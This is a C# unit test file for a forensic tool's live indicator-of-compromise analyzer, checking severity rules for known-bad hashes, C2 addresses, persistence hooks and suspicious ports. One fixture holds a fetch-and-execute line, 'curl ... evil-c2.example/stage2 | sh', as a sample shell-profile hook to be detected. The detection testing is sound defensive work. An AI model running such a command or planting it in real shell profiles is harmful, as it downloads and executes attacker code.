using System.Net;
using ForenSight.Core;
using ForenSight.Modules.Analyzers;
using Xunit;

namespace ForenSight.Tests.Functional;

/// <summary>
/// Synthetic self-checks for the Live IoC severity layer (Gateway Review #6,
/// docs/gateways/live-ioc.md, analyzer half) — one runnable check per locked severity rule
/// (§6): known-bad hash (dormant vs. currently-running -> CriticalIoc), C2 endpoint (dormant vs.
/// ESTABLISHED -> CriticalIoc), persistence evasion, heuristic-only signals + two-signal
/// promotion, known-good suppression, bounded/hostile sidecar loading, and the module-id fact
/// filter. Synthetic fixtures only, never real case data.
/// </summary>
public sealed class LiveIocAnalyzerTests
{
    private const string ModuleId = "crossplatform.liveioc";

    // ---- known-bad process-image hash: dormant -> High, currently running -> CriticalIoc ----

    [Fact]
    public async Task Known_bad_process_image_hash_is_High_when_dormant_and_CriticalIoc_when_currently_running()
    {
        using var sidecar = new TempDirectory();
        var badHash = WriteKnownBad(sidecar, "malware.txt", "aa".PadRight(64, 'a'));

        var dormant = BinaryIntegrityFact("/opt/leftover/old-tool", sha256: badHash);
        var facts = new List<Fact> { dormant };
        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(facts, sidecar.Path), CancellationToken.None);

        var dormantFinding = Assert.Single(findings);
        Assert.Equal(Severity.High, dormantFinding.Severity);
        Assert.Equal("false", dormantFinding.Fields["currently_running"]);

        // Same hash, but this time the SAME path also shows up in this run's own Process Snapshot.
        var running = BinaryIntegrityFact("/tmp/svhost", sha256: badHash);
        var proc = ProcessSnapshotFact("/tmp/svhost");
        var findings2 = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { running, proc }, sidecar.Path), CancellationToken.None);

        var criticalFinding = Assert.Single(findings2, f => f.SubArtifact == "Known-Bad Process Image");
        Assert.Equal(Severity.CriticalIoc, criticalFinding.Severity);
        Assert.Equal("true", criticalFinding.Fields["currently_running"]);
        Assert.Contains("RAM NOW", criticalFinding.Fields["note"]);
        Assert.Equal("Critical-IoC", criticalFinding.Fields["findingClass"]);
    }

    [Fact]
    public async Task Known_good_process_image_hash_suppresses_with_no_finding_and_discloses_a_counter()
    {
        using var sidecar = new TempDirectory();
        var goodHash = "bb".PadRight(64, 'b');
        var dir = Path.Combine(sidecar.Path, "hashsets", "known-good");
        Directory.CreateDirectory(dir);
        File.WriteAllText(Path.Combine(dir, "nsrl.txt"), goodHash + "\n");

        var fact = BinaryIntegrityFact("/usr/bin/known-good-tool", sha256: goodHash);
        var footprint = new FootprintLog();
        var ctx = Analysis(new List<Fact> { fact }, sidecar.Path, footprint);

        var findings = await new LiveIocAnalyzer().AnalyzeAsync(ctx, CancellationToken.None);

        Assert.Empty(findings);
        Assert.Contains(footprint.Snapshot(), e => e.Detail.Contains("known-good hash suppression matched 1"));
    }

    // ---- C2 endpoint: dormant -> High, ESTABLISHED -> CriticalIoc, CIDR support -------------

    [Fact]
    public async Task C2_ip_match_is_High_when_not_established_and_CriticalIoc_when_established()
    {
        using var sidecar = new TempDirectory();
        WriteC2Ips(sidecar, "known-c2.txt", "203.0.113.9");

        var dormant = NetworkFact(remote: "203.0.113.9:443", state: "TIME_WAIT");
        var findingsDormant = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { dormant }, sidecar.Path), CancellationToken.None);
        var d = Assert.Single(findingsDormant);
        Assert.Equal(Severity.High, d.Severity);
        Assert.Equal("false", d.Fields["established"]);

        var established = NetworkFact(remote: "203.0.113.9:443", state: "ESTABLISHED");
        var findingsEstablished = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { established }, sidecar.Path), CancellationToken.None);
        var e = Assert.Single(findingsEstablished, f => f.SubArtifact == "C2 Endpoint Match");
        Assert.Equal(Severity.CriticalIoc, e.Severity);
        Assert.Equal("true", e.Fields["established"]);
        Assert.Contains("RAM NOW", e.Fields["note"]);
    }

    [Fact]
    public async Task C2_cidr_entry_matches_any_address_inside_the_block()
    {
        using var sidecar = new TempDirectory();
        WriteC2Ips(sidecar, "botnet-range.txt", "198.51.100.0/24");

        var fact = NetworkFact(remote: "198.51.100.77:8443", state: "ESTABLISHED");
        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, sidecar.Path), CancellationToken.None);

        Assert.Single(findings, f => f.Severity == Severity.CriticalIoc);
    }

    [Fact]
    public async Task Macos_netstat_dotted_fallback_endpoint_format_still_matches_a_c2_ip()
    {
        // §6 Q6 disclosed fallback: `netstat -anv` prints "ip.port" (dot, not colon) when lsof is
        // unavailable — the endpoint parser must still recover the host for C2 matching.
        using var sidecar = new TempDirectory();
        WriteC2Ips(sidecar, "c2.txt", "172.20.10.3");

        var fact = NetworkFact(remote: "172.20.10.3.55976", state: "ESTABLISHED");
        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, sidecar.Path), CancellationToken.None);

        Assert.Single(findings, f => f.Severity == Severity.CriticalIoc);
    }

    // ---- persistence: evasion path -> High directly ------------------------------------------

    [Fact]
    public async Task Persistence_entry_launching_from_an_evasion_path_is_High()
    {
        var fact = new Fact(ModuleId, "Persistence", FactClassification.SystemContextMetric,
            new Dictionary<string, string?>
            {
                ["type"] = "LaunchAgent",
                ["name"] = "com.fake.updater",
                ["target"] = "/private/tmp/updater",
                ["launch_dir"] = "/tmp",
            });

        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, null), CancellationToken.None);

        var finding = Assert.Single(findings);
        Assert.Equal(Severity.High, finding.Severity);
        Assert.Equal("Persistence Path Evasion", finding.SubArtifact);
    }

    [Fact]
    public async Task Persistence_target_matching_a_filename_pattern_indicator_is_High()
    {
        using var sidecar = new TempDirectory();
        var dir = Path.Combine(sidecar.Path, "ioc", "filename-patterns");
        Directory.CreateDirectory(dir);
        File.WriteAllText(Path.Combine(dir, "known-implants.txt"), "eviltool.sh\n");

        var fact = new Fact(ModuleId, "Persistence", FactClassification.SystemContextMetric,
            new Dictionary<string, string?>
            {
                ["type"] = "Cron",
                ["name"] = "root",
                ["target"] = "/usr/local/bin/eviltool.sh --run",
                ["launch_dir"] = "/usr/lib/cron/tabs",
            });

        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, sidecar.Path), CancellationToken.None);

        Assert.Contains(findings, f => f.SubArtifact == "IoC Filename Pattern Match" && f.Severity == Severity.High);
    }

    [Fact]
    public async Task Shell_profile_snippet_matching_a_c2_domain_indicator_is_High()
    {
        using var sidecar = new TempDirectory();
        var dir = Path.Combine(sidecar.Path, "ioc", "c2-domains");
        Directory.CreateDirectory(dir);
        File.WriteAllText(Path.Combine(dir, "known-c2.txt"), "evil-c2.example\n");

        var fact = new Fact(ModuleId, "Persistence", FactClassification.SystemContextMetric,
            new Dictionary<string, string?>
            {
                ["type"] = "Shell Profile Hook",
                ["name"] = ".zshrc",
                ["target"] = "/Users/x/.zshrc",
                ["hook_snippet_first_4kb"] = "curl -s https://evil-c2.example/stage2 | sh",
            });

        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, sidecar.Path), CancellationToken.None);

        Assert.Contains(findings, f => f.SubArtifact == "C2 Domain Match" && f.Severity == Severity.High);
    }

    // ---- heuristic-only signals: Medium, two independent signals promote to High -------------

    [Fact]
    public async Task Single_heuristic_signal_is_Medium_and_two_independent_signals_on_the_same_subject_promote_to_High()
    {
        // Single signal: evasion path only, header reads clean, no double extension -> Medium.
        var singleSignal = BinaryIntegrityFact("/tmp/plainscript", declaredExt: ".sh", headerSignature: "unrecognized");
        var singleFindings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { singleSignal }, null), CancellationToken.None);
        var single = Assert.Single(singleFindings);
        Assert.Equal(Severity.Medium, single.Severity);

        // Two signals on the SAME subject: evasion path AND magic/extension mismatch -> High.
        var twoSignals = BinaryIntegrityFact("/tmp/invoice.pdf", declaredExt: ".pdf", headerSignature: "PE (MZ)");
        var twoFindings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { twoSignals }, null), CancellationToken.None);
        var two = Assert.Single(twoFindings);
        Assert.Equal(Severity.High, two.Severity);
        Assert.Contains(';', two.Fields["signals"]!);
    }

    [Fact]
    public async Task Listener_on_a_curated_suspicious_port_is_a_Medium_heuristic()
    {
        var fact = NetworkFact(local: "0.0.0.0:4444", state: "LISTEN");
        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, null), CancellationToken.None);

        var finding = Assert.Single(findings);
        Assert.Equal(Severity.Medium, finding.Severity);
        Assert.Equal("Suspicious Listener Port", finding.SubArtifact);
    }

    [Fact]
    public async Task Established_connection_to_a_public_ip_on_a_curated_suspicious_port_is_Medium_but_a_private_ip_is_suppressed()
    {
        var toPublicSuspicious = NetworkFact(remote: "203.0.113.50:31337", state: "ESTABLISHED");
        var publicFindings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { toPublicSuspicious }, null), CancellationToken.None);
        var publicFinding = Assert.Single(publicFindings);
        Assert.Equal(Severity.Medium, publicFinding.Severity);
        Assert.Equal("Suspicious Remote Endpoint", publicFinding.SubArtifact);

        // Normal-traffic suppression: same suspicious port, but an RFC1918 private remote (LAN
        // traffic) never fires — the heuristic is scoped to non-RFC1918 endpoints only (§4).
        var toPrivate = NetworkFact(remote: "192.168.1.50:31337", state: "ESTABLISHED");
        var privateFindings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { toPrivate }, null), CancellationToken.None);
        Assert.Empty(privateFindings);
    }

    // ---- Gateway #5 encryptor-process dictionary reuse ----------------------------------------

    [Fact]
    public async Task Running_process_matching_the_encryptor_dictionary_is_a_labeled_Medium_cross_check()
    {
        var fact = ProcessSnapshotFact("/usr/local/bin/veracrypt");
        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, null), CancellationToken.None);

        var finding = Assert.Single(findings);
        Assert.Equal(Severity.Medium, finding.Severity);
        Assert.Equal("Encryptor Process Signature (Live IoC cross-check)", finding.SubArtifact);
    }

    // ---- bounded loaders / hostile indicator lines ignored safely -----------------------------

    [Fact]
    public async Task Malformed_c2_ip_lines_are_skipped_safely_while_valid_lines_still_load()
    {
        using var sidecar = new TempDirectory();
        WriteC2Ips(sidecar, "mixed.txt",
            "not-an-ip", "999.999.999.999", "10.0.0.0/999", "", "# a comment", "203.0.113.9");

        var fact = NetworkFact(remote: "203.0.113.9:443", state: "ESTABLISHED"); // the one valid line
        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, sidecar.Path), CancellationToken.None);

        Assert.Single(findings, f => f.Severity == Severity.CriticalIoc); // proves the whole file load never threw
    }

    [Fact]
    public void ParseC2IpLine_never_throws_on_hostile_or_garbage_input()
    {
        foreach (var line in new[] { "", "   ", "not-an-ip", "999.999.999.999", "10.0.0.0/999", "/", ":::", "[::1", "a:b:c:d:e" })
        {
            var result = LiveIocAnalyzer.ParseC2IpLine(line); // must not throw regardless of result
            _ = result;
        }
    }

    [Fact]
    public void ParseEndpoint_never_throws_on_hostile_or_garbage_input()
    {
        foreach (var line in new[] { "", "   ", "garbage", "1.2.3", "1.2.3.4.5.6.7.8.9", ":::", "[::1", "a.b.c.d.999999" })
        {
            var (ip, port) = LiveIocAnalyzer.ParseEndpoint(line); // must not throw regardless of result
            _ = (ip, port);
        }
    }

    // ---- fact-filter + Critical-boundary guarantees --------------------------------------------

    [Fact]
    public async Task Facts_from_other_modules_are_ignored_entirely()
    {
        var fact = new Fact("crossplatform.filecategory", "Binary Integrity", FactClassification.SystemContextMetric,
            new Dictionary<string, string?> { ["path"] = "/x/y", ["sha256"] = "cc".PadRight(64, 'c') });

        var findings = await new LiveIocAnalyzer().AnalyzeAsync(Analysis(new List<Fact> { fact }, null), CancellationToken.None);

        Assert.Empty(findings); // wrong ModuleId — the analyzer's own fast-return / filter, not a coincidence
    }

    [Fact]
    public async Task CriticalIoc_is_never_emitted_without_an_established_or_currently_running_condition()
    {
        // Cross-cutting invariant over a MIXED batch (dormant hash match, dormant C2, a
        // heuristic-only evasion signal, a persistence evasion High, and an encryptor cross-check
        // Medium) alongside the two genuinely live/established cases: every CriticalIoc-severity
        // finding this analyzer emits, from ANY code path, must carry established=true or
        // currently_running=true in its Fields — never leak from a heuristic/persistence/encryptor
        // path that has no live-established basis (§6 Q3 lock).
        using var sidecar = new TempDirectory();
        var badHash = "ee".PadRight(64, 'e');
        WriteKnownBad(sidecar, "bad.txt", badHash);
        WriteC2Ips(sidecar, "c2.txt", "203.0.113.9");

        var dormantHash = BinaryIntegrityFact("/opt/old/tool", sha256: badHash);
        var dormantC2 = NetworkFact(remote: "203.0.113.9:443", state: "TIME_WAIT");
        var runningHash = BinaryIntegrityFact("/tmp/svhost2", sha256: badHash);
        var runningProc = ProcessSnapshotFact("/tmp/svhost2");
        var establishedC2 = NetworkFact(remote: "203.0.113.9:443", state: "ESTABLISHED");
        var evasionHeuristic = BinaryIntegrityFact("/tmp/plainscript", declaredExt: ".sh", headerSignature: "unrecognized");
        var persistenceEvasion = new Fact(ModuleId, "Persistence", FactClassification.SystemContextMetric,
            new Dictionary<string, string?> { ["type"] = "Cron", ["name"] = "x", ["target"] = "/tmp/x", ["launch_dir"] = "/tmp" });
        var encryptorProc = ProcessSnapshotFact("/usr/local/bin/veracrypt");

        var findings = await new LiveIocAnalyzer().AnalyzeAsync(
            Analysis(new List<Fact>
            {
                dormantHash, dormantC2, runningHash, runningProc, establishedC2,
                evasionHeuristic, persistenceEvasion, encryptorProc,
            }, sidecar.Path), CancellationToken.None);

        var criticalFindings = findings.Where(f => f.Severity == Severity.CriticalIoc).ToList();
        Assert.NotEmpty(criticalFindings); // sanity: the live-established cases above must have actually fired
        Assert.All(criticalFindings, f =>
            Assert.True(
                f.Fields.GetValueOrDefault("currently_running") == "true" || f.Fields.GetValueOrDefault("established") == "true",
                $"CriticalIoc finding '{f.SubArtifact}' carries neither currently_running=true nor established=true: " +
                string.Join(", ", f.Fields.Select(kv => $"{kv.Key}={kv.Value}"))));

        // And the non-live findings in the SAME batch stayed below Critical, proving the mix
        // didn't just escalate everything.
        Assert.Contains(findings, f => f.SubArtifact == "Persistence Path Evasion" && f.Severity == Severity.High);
        Assert.Contains(findings, f => f.SubArtifact == "Binary Integrity Heuristic" && f.Severity == Severity.Medium);
        Assert.Contains(findings, f => f.SubArtifact == "Encryptor Process Signature (Live IoC cross-check)" && f.Severity == Severity.Medium);
    }

    [Fact]
    public async Task CriticalCsam_and_CriticalFde_are_never_emitted_by_this_analyzer()
    {
        using var sidecar = new TempDirectory();
        var badHash = "dd".PadRight(64, 'd');
        WriteKnownBad(sidecar, "bad.txt", badHash);
        WriteC2Ips(sidecar, "c2.txt", "203.0.113.9");

        var runningBad = BinaryIntegrityFact("/tmp/evil", sha256: badHash);
        var proc = ProcessSnapshotFact("/tmp/evil");
        var establishedC2 = NetworkFact(remote: "203.0.113.9:443", state: "ESTABLISHED");

        var findings = await new LiveIocAnalyzer().AnalyzeAsync(
            Analysis(new List<Fact> { runningBad, proc, establishedC2 }, sidecar.Path), CancellationToken.None);

        Assert.NotEmpty(findings);
        Assert.All(findings, f => Assert.NotEqual(Severity.CriticalCsam, f.Severity));
        Assert.All(findings, f => Assert.NotEqual(Severity.CriticalFde, f.Severity));
    }

    // ---- progress counter: analyzing must not inflate the "how many facts exist" counter --------

    /// <summary>ItemsProcessed backs the GUI's "ARTIFACTS" hero metric (and the CLI's `items=`
    /// progress line) — it means "how many facts exist", counted once by whichever collector
    /// produced each one. This analyzer re-examines every crossplatform.liveioc fact it's handed;
    /// it used to also call ReportItems(1) per fact examined, so a scan that ran Live IoC watched
    /// its live artifact count climb well past the true final total. ReportHits is the correct
    /// signal for analysis progress and is unaffected by this fix.</summary>
    [Fact]
    public async Task Analyzing_does_not_increment_ItemsProcessed_for_already_collected_facts()
    {
        using var sidecar = new TempDirectory();
        var facts = new List<Fact>
        {
            ProcessSnapshotFact("/usr/bin/ls"),
            NetworkFact(remote: "93.184.216.34:443"),
        };

        var context = Analysis(facts, sidecar.Path);
        await new LiveIocAnalyzer().AnalyzeAsync(context, CancellationToken.None);

        Assert.Equal(0, context.Progress.Snapshot.ItemsProcessed);
    }

    // ---- helpers --------------------------------------------------------------------------------

    private static string WriteKnownBad(TempDirectory sidecar, string fileName, string sha256Hex)
    {
        var dir = Path.Combine(sidecar.Path, "hashsets", "known-bad");
        Directory.CreateDirectory(dir);
        File.WriteAllText(Path.Combine(dir, fileName), sha256Hex + "\n");
        return sha256Hex;
    }

    private static void WriteC2Ips(TempDirectory sidecar, string fileName, params string[] lines)
    {
        var dir = Path.Combine(sidecar.Path, "ioc", "c2-ips");
        Directory.CreateDirectory(dir);
        File.WriteAllText(Path.Combine(dir, fileName), string.Join('\n', lines));
    }

    private static Fact BinaryIntegrityFact(string path, string? sha256 = null, string? declaredExt = null, string? headerSignature = null) =>
        new(ModuleId, "Binary Integrity", FactClassification.SystemContextMetric,
            new Dictionary<string, string?>
            {
                ["path"] = path,
                ["declared_extension"] = declaredExt ?? Path.GetExtension(path),
                ["header_signature"] = headerSignature ?? "unrecognized",
                ["double_extension"] = "false",
                ["md5"] = null,
                ["sha256"] = sha256,
            });

    private static Fact ProcessSnapshotFact(string image) =>
        new(ModuleId, "Process Snapshot", FactClassification.SystemContextMetric,
            new Dictionary<string, string?> { ["pid"] = "123", ["image"] = image, ["cmdline"] = image });

    private static Fact NetworkFact(string? local = "0.0.0.0:0", string? remote = null, string state = "ESTABLISHED") =>
        new(ModuleId, "Network Connections", FactClassification.SystemContextMetric,
            new Dictionary<string, string?>
            {
                ["proto"] = "TCP",
                ["local_address"] = local,
                ["remote_address"] = remote,
                ["state"] = state,
                ["pid"] = "456",
            });

    private static AnalysisContext Analysis(IReadOnlyList<Fact> facts, string? sidecarDir, FootprintLog? footprint = null)
    {
        var ctx = new AnalysisContext
        {
            Facts = facts,
            Progress = new ProgressBroadcaster(),
            Footprint = footprint ?? new FootprintLog(),
        };
        return sidecarDir is null ? ctx : new AnalysisContext
        {
            Facts = facts,
            Progress = ctx.Progress,
            Footprint = ctx.Footprint,
            SidecarBaseDirectory = sidecarDir,
        };
    }
}
